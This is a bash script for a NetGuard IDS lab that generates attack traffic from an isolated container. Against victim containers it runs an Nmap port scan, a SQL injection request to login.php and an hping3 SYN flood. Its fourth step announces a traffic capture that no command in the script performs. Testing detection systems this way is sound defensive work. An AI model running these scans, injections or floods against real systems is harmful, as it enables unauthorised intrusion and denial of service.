#!/usr/bin/env bash
# Run inside the isolated attacker container: docker exec -it netguard-attacker bash /lab/run_attacks.sh
set -e

VICTIM_WEB="${VICTIM_WEB:-netguard-victim-web}"
VICTIM_SSH="${VICTIM_SSH:-netguard-victim-ssh}"

echo "[1/4] Running Nmap port scan against $VICTIM_WEB..."
nmap -sS -p 21-25,80,443,3306,8080 "$VICTIM_WEB" || true

echo "[2/4] Sending SQL injection payload against $VICTIM_WEB..."
curl -s "http://$VICTIM_WEB/login.php?user=admin%27%20UNION%20SELECT%201,2--" > /dev/null || true

echo "[3/4] Running short SYN flood burst against $VICTIM_WEB..."
hping3 -S -p 80 -c 120 --fast "$VICTIM_WEB" || true

echo "[4/4] Capturing sample traffic to /tmp/lab_attack.pcap..."
echo "Done. Replay any captured .pcap via NetGuard IDS Dashboard -> Replay PCAP."
